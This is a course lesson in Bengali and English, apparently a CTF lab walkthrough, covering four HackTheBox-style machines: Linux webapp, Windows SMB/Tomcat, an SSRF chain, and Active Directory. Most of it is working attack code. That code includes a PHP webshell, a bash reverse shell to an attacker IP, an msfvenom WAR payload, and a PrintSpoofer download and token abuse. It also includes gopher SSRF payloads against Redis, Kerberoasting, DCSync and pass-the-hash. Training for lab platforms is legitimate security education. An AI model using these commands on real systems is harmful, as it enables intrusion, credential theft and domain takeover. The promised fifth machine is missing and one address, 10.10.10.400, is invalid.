# ক্লাস ২৭: Real Lab Walkthroughs — 5 HackTheBox/TryHackMe Machine Methodology 🏗️

> **লেভেল:** Practical | **সময়:** ১০ ঘণ্টা | **পূর্বশর্ত:** All previous classes

---

## 🎯 এই ক্লাসে যা শিখব

- Standard pentest methodology (universal framework)
- Machine 1: Linux Easy (Webapp → RCE → PrivEsc)
- Machine 2: Windows Medium (SMB → RCE → Token abuse)
- Machine 3: Linux Medium (SSRF → Internal service → RCE)
- Machine 4: Active Directory (Domain enum → Kerberoast → DCSync)
- Machine 5: Hard/Insane approach (chaining multiple vulns)
- Note-taking methodology for CTF

---

## 📜 Universal Pentest Methodology

```
STANDARD ATTACK METHODOLOGY:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

PHASE 1: RECONNAISSANCE
├── Port scan (nmap all ports)
├── Service enumeration (version detection, scripts)
├── Web: directory brute force, tech fingerprint
└── DNS, SMTP, SMB enumeration (if applicable)

PHASE 2: VULNERABILITY IDENTIFICATION
├── Search CVEs for identified versions
├── Check default credentials
├── Manual testing of web apps
└── Run automated scanners (nikto, nuclei)

PHASE 3: EXPLOITATION
├── Choose most promising vector
├── Get initial foothold (RCE/shell)
└── Document everything!

PHASE 4: POST-EXPLOITATION
├── Enumerate system (user, OS, network, processes)
├── Find privilege escalation paths
├── Escalate to root/admin
└── Dump credentials & loot

PHASE 5: LATERAL MOVEMENT (if network)
├── Enumerate internal network
├── Pivot to new hosts
└── Repeat phases 1-4

NOTE-TAKING:
→ Use Obsidian / CherryTree / Notion
→ Document: all commands run, all findings, screenshots
→ Create machine folder: scans/, exploits/, loot/
```

---

## 🐧 Machine 1: Linux Easy — Webapp → RCE → PrivEsc

```bash
# ═══════════════════════════════════════════════
# TARGET: 10.10.10.100 (HackTheBox-style Linux Easy)
# GOAL: user.txt + root.txt
# ═══════════════════════════════════════════════

TARGET="10.10.10.100"
mkdir -p machine1/{scans,exploits,loot}

# ─────────────────────────────────────────────
# PHASE 1: RECONNAISSANCE
# ─────────────────────────────────────────────

# Initial fast scan:
nmap -sV -sC -oA machine1/scans/initial $TARGET
# Results:
# 22/tcp open  ssh    OpenSSH 7.9
# 80/tcp open  http   Apache httpd 2.4.38

# Full port scan (background):
nmap -p- --min-rate 10000 -oA machine1/scans/allports $TARGET &

# Web enumeration:
gobuster dir -u "http://$TARGET" \
    -w /usr/share/wordlists/dirb/common.txt \
    -t 50 --no-error -o machine1/scans/gobuster.txt

# Results: /admin (403), /uploads (200), /login (200)

# Tech fingerprint:
whatweb "http://$TARGET"
# Results: PHP/7.3, Apache, CMS: ManageEngine ServiceDesk 11.0

# ─────────────────────────────────────────────
# PHASE 2: VULNERABILITY
# ─────────────────────────────────────────────

# Search for CVEs:
searchsploit "ManageEngine ServiceDesk 11"
# → CVE-2021-44228: Log4Shell in ServiceDesk
# → CVE-2019-12189: File upload RCE

# Also check: default creds
# admin/admin, admin/password, guest/guest

curl -s -X POST "http://$TARGET/login" \
    -d "username=admin&password=admin" | grep -i "logout\|dashboard"
# SUCCESS! Default creds worked!

# ─────────────────────────────────────────────
# PHASE 3: EXPLOITATION — File Upload RCE
# ─────────────────────────────────────────────

# Authenticated file upload to /upload endpoint:
# Create PHP webshell:
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload via Burp (bypass extension filter with .php5 or Content-Type trick):
curl -F "file=@shell.php;type=image/jpeg" \
    -b "JSESSIONID=AUTH_COOKIE" \
    "http://$TARGET/upload"

# Access webshell:
curl "http://$TARGET/uploads/shell.php?cmd=id"
# uid=33(www-data) gid=33(www-data)

# Upgrade to reverse shell:
# Listener:
nc -lvnp 4444 &

# Send reverse shell:
PAYLOAD='bash -c "bash -i >& /dev/tcp/10.10.14.1/4444 0>&1"'
ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")
curl "http://$TARGET/uploads/shell.php?cmd=$ENCODED"

# Upgrade TTY:
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z → stty raw -echo; fg

# ─────────────────────────────────────────────
# PHASE 4: POST-EXPLOITATION & PRIVESC
# ─────────────────────────────────────────────

# Get user flag:
find / -name "user.txt" 2>/dev/null
cat /home/servicedesk/user.txt

# Enumerate for privesc:
sudo -l
# (www-data) NOPASSWD: /usr/bin/python3 /opt/check_status.py

find / -perm -4000 -type f 2>/dev/null  # SUID binaries
ls -la /opt/check_status.py
# -rw-rw-rw- → WORLD WRITABLE!

# PrivEsc: Overwrite writable script that runs as sudo:
echo "import os; os.system('chmod +s /bin/bash')" > /opt/check_status.py
sudo /usr/bin/python3 /opt/check_status.py
/bin/bash -p  # Root shell!

cat /root/root.txt  # GG!
```

---

## 🪟 Machine 2: Windows Medium — SMB → RCE → Token Abuse

```bash
# ═══════════════════════════════════════════════
# TARGET: 10.10.10.200 (Windows Medium)
# ═══════════════════════════════════════════════

TARGET="10.10.10.200"

# RECON:
nmap -sV -sC -p- --min-rate 5000 $TARGET
# 135/tcp  open  msrpc
# 139/tcp  open  netbios-ssn
# 445/tcp  open  microsoft-ds
# 3389/tcp open  ms-wbt-server (RDP!)
# 8080/tcp open  http  Apache Tomcat 9.0.13

# ─────────────────────────────────────────────
# SMB ENUMERATION:
# ─────────────────────────────────────────────
smbclient -L //$TARGET -N           # List shares
# SHARE → Public (accessible!)
smbclient //$TARGET/Public -N
# smb: \> ls → found "backup.zip"
get backup.zip

unzip backup.zip  # Password protected
zip2john backup.zip > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password: password123

# Inside: tomcat-users.xml
cat tomcat-users.xml
# <user username="manager" password="s3cr3t!!" roles="manager-gui,manager-script"/>

# ─────────────────────────────────────────────
# TOMCAT MANAGER RCE (WAR deployment):
# ─────────────────────────────────────────────
# Create malicious WAR:
msfvenom -p java/jsp_shell_reverse_tcp \
    LHOST=10.10.14.1 LPORT=4444 \
    -f war -o shell.war

# Upload via Tomcat manager:
curl -u "manager:s3cr3t!!" -T shell.war \
    "http://$TARGET:8080/manager/text/deploy?path=/shell"

# Trigger:
nc -lvnp 4444 &
curl "http://$TARGET:8080/shell/"

# ─────────────────────────────────────────────
# WINDOWS PRIVESC — Token Impersonation:
# ─────────────────────────────────────────────
# whoami /priv → SeImpersonatePrivilege ENABLED!
# → PrintSpoofer / GodPotato!

# Upload tool:
curl http://10.10.14.1:8000/PrintSpoofer64.exe -o C:\Windows\Temp\ps.exe

# Escalate:
C:\Windows\Temp\ps.exe -i -c "whoami"
# nt authority\system

# Get flags:
type C:\Users\user\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

---

## 🌐 Machine 3: Linux Medium — SSRF → Internal → RCE

```bash
# ═══════════════════════════════════════════════
# TARGET: 10.10.10.300 (Linux Medium — SSRF chain)
# ═══════════════════════════════════════════════

TARGET="10.10.10.300"

# RECON: Only port 80 open
nmap -sV -sC $TARGET
# 80/tcp open http

# WEB ENUM:
gobuster dir -u "http://$TARGET" \
    -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt

# Found: /report (POST endpoint - URL scanner feature)

# TEST SSRF:
# This endpoint fetches a URL:
curl -X POST "http://$TARGET/report" \
    -d "url=http://10.10.14.1:8080"
# Our HTTP server receives a hit! → SSRF confirmed!

# Enumerate internal services via SSRF:
python3 << 'EOF'
import requests
import threading

TARGET = "http://10.10.10.300/report"

def probe(port):
    try:
        r = requests.post(TARGET,
            data={"url": f"http://127.0.0.1:{port}"},
            timeout=3)
        if len(r.text) > 100 or "200" in r.text:
            print(f"[OPEN] Port {port}: {r.text[:100]}")
    except:
        pass

threads = [threading.Thread(target=probe, args=(p,))
           for p in [22,80,8080,8443,9090,5000,3000,6379,5432,3306,11211]]
for t in threads: t.start()
for t in threads: t.join()
EOF

# Found: Port 9090 — Prometheus (internal!)
# Access via SSRF:
curl -X POST "http://$TARGET/report" \
    -d "url=http://127.0.0.1:9090/api/v1/targets"

# Found: 6379 Redis (no auth!)
curl -X POST "http://$TARGET/report" \
    -d "url=http://127.0.0.1:6379/"

# Redis RCE via SSRF:
# Redis RESP protocol via SSRF — write SSH key to authorized_keys!
curl -X POST "http://$TARGET/report" \
    -d "url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A..."
# (use Gopherus tool to generate gopher:// payloads)

# Install Gopherus:
pip3 install gopherus
gopherus --exploit redis

# SSH in with our key:
ssh -i id_rsa root@$TARGET
cat /root/root.txt
```

---

## 🏰 Machine 4: Active Directory Chain

```bash
# ═══════════════════════════════════════════════
# TARGET: 10.10.10.400 (AD Machine)
# Domain: CORP.LOCAL
# ═══════════════════════════════════════════════

DCIP="10.10.10.400"
DOMAIN="CORP.LOCAL"

# INITIAL RECON → found login page
# Credentials from earlier enum: jsmith / Winter2024!

# Enumerate AD:
bloodhound-python -c all -u jsmith -p "Winter2024!" \
    -d corp.local -ns $DCIP --zip
# Upload zip to BloodHound GUI

# BloodHound shows: jsmith → (MemberOf) → IT_Support
# IT_Support → (GenericWrite) → DatabaseAdmins
# DatabaseAdmins → (MemberOf) → Domain Admins ← POSSIBLE PATH!

# KERBEROASTING (get TGS tickets for SPNs):
impacket-GetUserSPNs \
    corp.local/jsmith:"Winter2024!" \
    -dc-ip $DCIP -request

# Hash found!
# $krb5tgs$23$*SQLSvc$CORP.LOCAL$MSSQLSvc/sql01.corp.local...

# Crack:
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
# SQLSvc:Passw0rd2023!

# With SQLSvc creds → check SQL server access:
impacket-mssqlclient corp.local/SQLSvc:"Passw0rd2023!"@10.10.10.410

# SQL server xp_cmdshell:
SQL> EXEC xp_cmdshell 'whoami'
# corp\sqlsvc

# Already in DatabaseAdmins group! Use BloodHound path:
# GenericWrite on DatabaseAdmins → add ourselves:
impacket-dacledit corp.local/SQLSvc:"Passw0rd2023!" \
    -action write -rights WriteMembers \
    -principal SQLSvc -target "DatabaseAdmins" \
    -dc-ip $DCIP

# Now member of DatabaseAdmins → path to Domain Admin
# DCSync attack:
impacket-secretsdump corp.local/SQLSvc:"Passw0rd2023!" \
    -dc-ip $DCIP -just-dc

# Got Administrator NTLM hash!
# Pass-the-Hash:
impacket-psexec corp.local/Administrator@$DCIP \
    -hashes :<NTLM_HASH>
# Got SYSTEM on DC!

type C:\Users\Administrator\Desktop\root.txt
```

---

## 📓 CTF Note-Taking Template

````markdown
# [Machine Name] — [Difficulty] — [Platform]

**IP:** 10.10.10.X  
**OS:** Linux/Windows  
**Status:** [ ] In Progress / [x] Completed

## Flags

- user.txt: `flag{...}`
- root.txt: `flag{...}`

## Attack Path

1. Port scan → **80, 22** open
2. Web → **ManageEngine v11** running
3. Default creds → **admin/admin** → authenticated
4. File upload → **.php bypassed** → got **web shell**
5. Upgrade → **reverse shell** as www-data
6. PrivEsc → **writable sudo script** → root

## Scans

```bash
nmap -sV -sC -oA scans/initial 10.10.10.X
gobuster dir -u http://10.10.10.X -w common.txt
```
````

## PrivEsc Vectors Found

- `sudo -l`: /usr/bin/python3 /opt/check_status.py (NOPASSWD)
- SUID binaries: /usr/bin/python3.6
- Writable files: /opt/check_status.py (world-writable!)

```

---

## ✅ চেকলিস্ট

- [ ] HackTheBox বা TryHackMe account তৈরি করেছি
- [ ] প্রথম Easy Linux machine সম্পূর্ণ করেছি
- [ ] BloodHound দিয়ে AD attack path visualize করেছি
- [ ] Kerberoasting করেছি ও hash crack করেছি
- [ ] Token impersonation (PrintSpoofer) Windows-এ test করেছি
- [ ] SSRF → Redis exploit chain বুঝেছি
- [ ] CherryTree বা Obsidian-এ note-taking practice করেছি
- [ ] প্রতিটি কমান্ড document করে রেখেছি
```
